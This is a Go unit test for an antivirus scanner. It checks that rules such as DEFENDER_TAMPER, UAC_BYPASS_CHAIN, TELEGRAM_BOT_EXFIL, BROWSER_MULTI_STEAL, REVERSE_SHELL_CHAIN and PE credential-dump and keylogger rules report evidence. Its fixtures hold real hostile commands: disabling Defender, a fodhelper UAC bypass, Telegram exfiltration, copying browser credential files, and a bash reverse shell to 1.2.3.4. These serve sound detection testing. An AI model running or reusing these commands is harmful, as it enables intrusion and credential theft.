package av

import "testing"

func TestV8EvidenceAndSnippet(t *testing.T) {
	cases := []struct{ name, body, rule string }{
		{"tamper.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true", "DEFENDER_TAMPER"},
		{"uac.ps1", "reg add HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command /v DelegateExecute; fodhelper.exe", "UAC_BYPASS_CHAIN"},
		{"tg.ps1", "Invoke-RestMethod https://api.telegram.org/bot1/sendDocument -InFile login data", "TELEGRAM_BOT_EXFIL"},
		{"steal.ps1", "Copy-Item 'Login Data'; Copy-Item 'Cookies'; Copy-Item 'Local State'; Compress-Archive x *", "BROWSER_MULTI_STEAL"},
		{"rev.ps1", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "REVERSE_SHELL_CHAIN"},
	}
	for _, tc := range cases {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		found := false
		for _, f := range r.Findings {
			if f.RuleID == tc.rule {
				found = true
				if len(f.Evidence) == 0 || f.Snippet == "" {
					t.Fatalf("%s: missing evidence/snippet: %+v", tc.rule, f)
				}
			}
		}
		if !found {
			t.Fatalf("%s not found: %+v", tc.rule, r.Findings)
		}
	}
	pe := append(v2TestPE(), []byte("MiniDumpWriteDump lsass GetAsyncKeyState SetWindowsHookEx GetForegroundWindow")...)
	r := avScanBytes(t, "pe.bin", pe, nil)
	for _, rule := range []string{"PE_CREDENTIAL_DUMP", "PE_KEYLOGGER_CHAIN"} {
		ok := false
		for _, f := range r.Findings {
			if f.RuleID == rule && len(f.Evidence) > 0 && f.Snippet != "" {
				ok = true
			}
		}
		if !ok {
			t.Fatalf("PE rule %s without evidence: %+v", rule, r.Findings)
		}
	}
}
